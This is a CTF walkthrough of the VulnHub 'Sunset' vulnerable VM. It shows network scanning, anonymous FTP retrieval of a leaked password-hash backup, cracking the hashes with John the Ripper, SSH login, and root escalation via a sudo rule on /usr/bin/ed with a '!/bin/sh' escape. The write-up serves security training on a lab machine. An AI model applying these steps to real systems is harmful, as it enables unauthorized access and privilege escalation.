# Sunset CTF Walkthrough

Sunset is a beginner-friendly boot2root machine. The goal is to enumerate an FTP service, pull down a leaked credential backup, crack the password hashes, and use a SUID/sudo misconfiguration on `/usr/bin/ed` to escalate to root.

**Target:** `192.168.56.102`
**Attacker:** Kali Linux
**Techniques:** Network discovery, anonymous FTP enumeration, hash cracking (John the Ripper), sudo privilege escalation

---

## Step 1: Network Discovery and Scanning

First, find the target on the network and identify its IP address:

```bash
sudo netdiscover
```

![netdiscover output](images/01-netdiscover.png)

The target machine shows up at `192.168.56.102`.

Next, scan the target for open ports and running services:

```bash
nmap -A 192.168.56.102
```

![nmap scan results](images/02-nmap-scan.png)

The scan reveals two open ports:
- **21/tcp** — FTP (pyftpdlib 1.5.5), with **anonymous login allowed**
- **22/tcp** — SSH (OpenSSH 7.9p1 Debian)

The anonymous FTP access is the way in.

---

## Step 2: Enumeration via Anonymous FTP

Log in to FTP anonymously and grab any files sitting on the server:

```bash
ftp sunset@192.168.56.102
# Username: anonymous
# Password: anonymous
ls
get backup
bye
```

![anonymous FTP login and file download](images/03-ftp-anonymous-login.png)

A file named `backup` is sitting on the FTP root. Download it, then inspect it:

```bash
cat backup
```

![backup file contents showing password hashes](images/04-backup-file-hashes.png)

The file contains a set of SHA-512 crypt password hashes for several users, including one for `sunset`.

---

## Step 3: Cracking the Password Hash

Copy the hash for the `sunset` user into `hash.txt`, then crack it with John the Ripper:

```bash
john hash.txt
```

![John the Ripper cracking the password](images/05-john-crack-password.png)

John recovers the password: **`cheer14`**

---

## Step 4: Exploitation and Privilege Escalation

With valid credentials, SSH into the box as `sunset`:

```bash
ssh sunset@192.168.56.102
# Password: cheer14

ls
cat user.txt
sudo -l
```

`sudo -l` reveals that the `sunset` user can run `/usr/bin/ed` as root with no password:

```
User sunset may run the following commands on sunset:
    (root) NOPASSWD: /usr/bin/ed
```

`ed` is a text editor with no built-in restrictions on shelling out, which makes it a classic sudo privilege-escalation vector ([GTFOBins](https://gtfobins.github.io/gtfobins/ed/)):

```bash
sudo /usr/bin/ed
!/bin/sh
id
cd /root
cat flag.txt
```

![SSH session escalating to root and reading flag.txt](images/06-ssh-privesc-rootflag.png)

`id` confirms `uid=0(root)`, and the root flag is captured from `/root/flag.txt`.

---

## Summary

| Stage | Technique |
|---|---|
| Recon | `netdiscover`, `nmap -A` |
| Initial access | Anonymous FTP login |
| Credential access | Leaked backup file with password hashes |
| Cracking | John the Ripper |
| Privilege escalation | `sudo` misconfiguration on `/usr/bin/ed` |

**Key takeaway:** anonymous FTP access combined with a world-readable backup of password hashes is enough to fully compromise this box, and an overly permissive sudo rule on a text editor turns a low-privilege shell into root.

---

*Walkthrough performed on Kali Linux against the Sunset vulnerable VM (VulnHub).*
